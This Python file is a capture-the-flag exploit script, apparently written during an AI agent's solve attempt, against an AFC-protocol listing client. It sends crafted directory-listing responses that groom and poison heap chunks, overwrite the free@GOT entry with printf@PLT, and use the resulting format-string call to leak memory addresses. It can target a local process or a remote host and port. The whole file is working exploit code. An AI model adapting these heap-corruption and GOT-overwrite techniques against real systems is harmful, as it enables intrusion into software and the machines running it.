#!/usr/bin/env python3
from __future__ import annotations

import argparse
import fcntl
import os
import re
import socket
import struct
import subprocess
import sys
import time
from pathlib import Path
from typing import Optional, Tuple

AFC_MAGIC = b"CFA6LPAA"
HDR = 0x28
AFC_OP_DATA = 2

ROOT = Path(__file__).resolve().parents[2]
ATTEMPT = Path(__file__).resolve().parent
APP_ROOT = ROOT / "solve" / "attempt-codex-02" / "app-root"
APP_LD = APP_ROOT / "lib-x86_64-linux-gnu" / "ld-2.31.so"
APP_LIBS = ":".join([
    str(APP_ROOT / "lib-x86_64-linux-gnu"),
    str(APP_ROOT / "usr-local" / "lib"),
])
APP_AFC_LIST = APP_ROOT / "app" / "afc_list"
APP_RUN = ROOT / "solve" / "attempt-codex-02" / "run_afc_extracted.sh"

HANDOUT_LIBC = ROOT / "handout" / "pwn_ppp" / "libc.so.6"

FREE_GOT = 0x404070
PRINTF_PLT = 0x4011C0

RX_LEN = 0x408
LIST_CHUNK = 0x50


def p64(x: int) -> bytes:
    return struct.pack("<Q", x & 0xFFFFFFFFFFFFFFFF)


def u64(b: bytes) -> int:
    return struct.unpack("<Q", b.ljust(8, b"\0")[:8])[0]


def req2chunk(n: int) -> int:
    return max(0x20, (n + 8 + 0xF) & ~0xF)


class Tube:
    def send(self, data: bytes) -> None:
        raise NotImplementedError

    def recv(self, n: int, timeout: float = 5.0) -> bytes:
        raise NotImplementedError

    def close(self) -> None:
        pass


class ProcessTube(Tube):
    def __init__(self) -> None:
        parent, child = socket.socketpair()
        self.proc = subprocess.Popen(
            ["setarch", "x86_64", "-R", str(APP_RUN)],
            stdin=child,
            stdout=child,
            stderr=child,
            bufsize=0,
            close_fds=True,
        )
        child.close()
        self.sock = parent
        self.sock.setblocking(False)
        fcntl.fcntl(self.sock.fileno(), fcntl.F_SETFL, os.O_NONBLOCK)

    def send(self, data: bytes) -> None:
        self.sock.sendall(data)

    def recv(self, n: int, timeout: float = 5.0) -> bytes:
        end = time.time() + timeout
        out = bytearray()
        while len(out) < n and time.time() < end:
            try:
                chunk = self.sock.recv(n - len(out))
            except BlockingIOError:
                time.sleep(0.005)
                continue
            if not chunk:
                if self.proc.poll() is not None:
                    break
                time.sleep(0.005)
                continue
            out += chunk
        return bytes(out)

    def close(self) -> None:
        self.sock.close()
        if self.proc.poll() is None:
            self.proc.terminate()
            try:
                self.proc.wait(timeout=1)
            except subprocess.TimeoutExpired:
                self.proc.kill()


class SocketTube(Tube):
    def __init__(self, host: str, port: int) -> None:
        self.sock = socket.create_connection((host, port), timeout=8.0)
        self.sock.settimeout(0.05)

    def send(self, data: bytes) -> None:
        self.sock.sendall(data)

    def recv(self, n: int, timeout: float = 5.0) -> bytes:
        end = time.time() + timeout
        out = bytearray()
        while len(out) < n and time.time() < end:
            try:
                chunk = self.sock.recv(n - len(out))
            except socket.timeout:
                continue
            if not chunk:
                break
            out += chunk
        return bytes(out)

    def close(self) -> None:
        self.sock.close()


def recv_until(t: Tube, marker: bytes, timeout: float = 5.0) -> bytes:
    end = time.time() + timeout
    out = bytearray()
    while marker not in out and time.time() < end:
        c = t.recv(1, timeout=0.05)
        if c:
            out += c
    return bytes(out)


def drain(t: Tube, timeout: float = 1.0) -> bytes:
    end = time.time() + timeout
    out = bytearray()
    while time.time() < end:
        c = t.recv(4096, timeout=0.05)
        if c:
            out += c
            end = time.time() + timeout
        else:
            time.sleep(0.01)
    return bytes(out)


def send_command(t: Tube, command: str) -> None:
    t.send(command.encode() + b"\n")


def read_request(t: Tube) -> Tuple[int, int, int, int, bytes]:
    hdr = t.recv(HDR, timeout=5.0)
    if len(hdr) != HDR:
        raise RuntimeError(f"short AFC header: {len(hdr)} {hdr!r}")
    magic, entire, this_len, pkt, op = struct.unpack("<8sQQQQ", hdr)
    if magic != AFC_MAGIC:
        raise RuntimeError(f"bad AFC magic/desync: {hdr!r}")
    payload_len = entire - HDR
    payload = t.recv(payload_len, timeout=5.0) if payload_len else b""
    if len(payload) != payload_len:
        raise RuntimeError(f"short AFC payload: wanted {payload_len}, got {len(payload)}")
    return entire, this_len, pkt, op, payload


def afc_packet(payload: bytes, entire_payload_len: Optional[int] = None, pkt: int = 1) -> bytes:
    if entire_payload_len is None:
        entire_payload_len = len(payload)
    return struct.pack(
        "<8sQQQQ",
        AFC_MAGIC,
        HDR + entire_payload_len,
        HDR + len(payload),
        pkt,
        AFC_OP_DATA,
    ) + payload


def cstring(entries: list[bytes]) -> bytes:
    if any(b"\0" in e for e in entries):
        raise ValueError("entry contains an interior NUL")
    return b"".join(e + b"\0" for e in entries)


def first_groom_payload() -> bytes:
    entries = [
        b"a",              # 0x20 head for final low-byte write chain
        b"b",              # second 0x20
        b"C" * 0x20,       # 0x30 head
        b"D" * 0x20,       # second 0x30
        b"E" * 0x30,       # 0x40 head
        b"F" * 0x30,       # second 0x40
        b"G" * 0x50,       # non-conflicting 0x60 entry; keeps list count at 7
    ]
    payload = cstring(entries)
    assert payload.count(b"\0") == 7
    assert len(payload) <= RX_LEN
    return payload + b"g" * (RX_LEN - len(payload))


def zero5_entry() -> bytes:
    # Returned at 0x404050 by the 0x30 poison.  Length 0x25 places the
    # terminating NUL at 0x404075, clearing byte 5 of free@GOT.
    return b"P" * 0x25


def zero4_entry(final_low0: int) -> bytes:
    # Returned at 0x404040 by the 0x40 poison.  Length 0x34 places the
    # terminating NUL at 0x404074, clearing byte 4 of free@GOT.  Offset 0x30 is
    # free@GOT byte 0; the final 0x20 write sets bytes 1..3.
    data = bytearray(b"R" * 0x34)
    data[0x30] = final_low0
    return bytes(data)


def leak_format(start: int, count: int) -> bytes:
    specs = [f"%{i}$p|".encode() for i in range(start, start + count)]
    fmt = b"LEAK|" + b"".join(specs)
    assert len(fmt) < RX_LEN
    return fmt


def second_payload(fmt: bytes) -> bytes:
    entries = [
        b"0" * 0x20,                 # consume real 0x30
        zero5_entry(),               # 0x30 target 0x404050
        b"1" * 0x30,                 # consume real 0x40
        zero4_entry(PRINTF_PLT & 0xFF),
        b"X",                        # consume real 0x20
        bytes([(PRINTF_PLT >> 8) & 0xFF, (PRINTF_PLT >> 16) & 0xFF]),
        fmt,                         # first cleanup call: printf(format)
    ]
    payload = cstring(entries)
    assert payload.count(b"\0") == 7
    assert len(payload) <= RX_LEN
    payload += b"p" * (RX_LEN - len(payload))

    # Offsets are from the receive-buffer user pointer to each following
    # chunk's size field.  RX_LEN is 8 mod 16, so the next size field is at
    # exactly RX_LEN.
    out = bytearray(payload)
    def put_q(off: int, value: int) -> None:
        end = off + 8
        if len(out) < end:
            out.extend(b"Q" * (end - len(out)))
        out[off:end] = p64(value)

    # list chunk: count=7 -> (7+1)*8 user bytes -> 0x50 chunk.  We do not need
    # its fd because no later 0x50 allocation is part of this stage.
    put_q(RX_LEN, 0x51)
    put_q(RX_LEN + 8, 0)

    off_20 = RX_LEN + LIST_CHUNK
    off_30 = off_20 + 0x20 + 0x20
    off_40 = off_30 + 0x30 + 0x30
    put_q(off_20, 0x21)
    put_q(off_20 + 8, FREE_GOT + 1)
    put_q(off_30, 0x31)
    put_q(off_30 + 8, 0x404050)
    put_q(off_40, 0x41)
    put_q(off_40 + 8, 0x404040)
    return bytes(out)


def do_ls_response(t: Tube, payload: bytes, entire_payload_len: int) -> bytes:
    recv_until(t, b"afc> ", timeout=5.0)
    send_command(t, "ls /")
    _entire, _this_len, pkt, _op, _payload = read_request(t)
    t.send(afc_packet(payload, entire_payload_len=entire_payload_len, pkt=pkt))
    return drain(t, timeout=2.0)


def run_leak(t: Tube, fmt: bytes) -> bytes:
    out = bytearray()
    out += do_ls_response(t, first_groom_payload(), RX_LEN)
    out += do_ls_response(t, second_payload(fmt), RX_LEN)
    out += drain(t, timeout=2.0)
    return bytes(out)


def parse_printf_leaks(out: bytes) -> list[int]:
    vals: list[int] = []
    for m in re.finditer(rb"LEAK\|([^\r\n]+)", out):
        row = m.group(1)
        if b"%p" in row:
            continue
        for item in row.split(b"|"):
            if not item.startswith(b"0x"):
                continue
            try:
                vals.append(int(item, 16))
            except ValueError:
                pass
    return vals


def plausible_libc_base(x: int) -> bool:
    return x & 0xFFF == 0 and 0x700000000000 <= x <= 0x800000000000


def main(argv=None) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--local", action="store_true")
    ap.add_argument("--host")
    ap.add_argument("--port", type=int, default=1337)
    ap.add_argument("--raw-out", type=Path)
    ap.add_argument("--fmt-start", type=int, default=1)
    ap.add_argument("--fmt-count", type=int, default=80)
    args = ap.parse_args(argv)

    if args.local:
        t: Tube = ProcessTube()
    elif args.host:
        t = SocketTube(args.host, args.port)
    else:
        ap.error("choose --local or --host")

    try:
        out = run_leak(t, leak_format(args.fmt_start, args.fmt_count))
    finally:
        t.close()

    if args.raw_out:
        args.raw_out.write_bytes(out)
    sys.stdout.buffer.write(out)
    if out and not out.endswith(b"\n"):
        sys.stdout.buffer.write(b"\n")
    leaks = parse_printf_leaks(out)
    print("[parsed]", " ".join(hex(x) for x in leaks), file=sys.stderr)
    return 0 if leaks else 2


if __name__ == "__main__":
    raise SystemExit(main())
